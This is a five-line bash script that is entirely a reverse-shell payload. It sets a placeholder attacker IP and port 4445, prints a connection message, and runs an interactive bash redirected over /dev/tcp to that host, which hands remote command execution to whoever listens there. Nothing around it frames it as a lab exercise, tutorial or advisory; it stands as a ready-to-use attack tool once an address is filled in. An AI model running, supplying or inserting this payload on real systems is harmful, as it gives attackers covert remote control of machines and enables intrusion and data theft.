#!/bin/bash
ATTACKER_IP="ATTACKER_IP_HERE"
PORT="4445"
echo "[*] Connecting to $ATTACKER_IP:$PORT..."
bash -i >& /dev/tcp/$ATTACKER_IP/$PORT 0>&1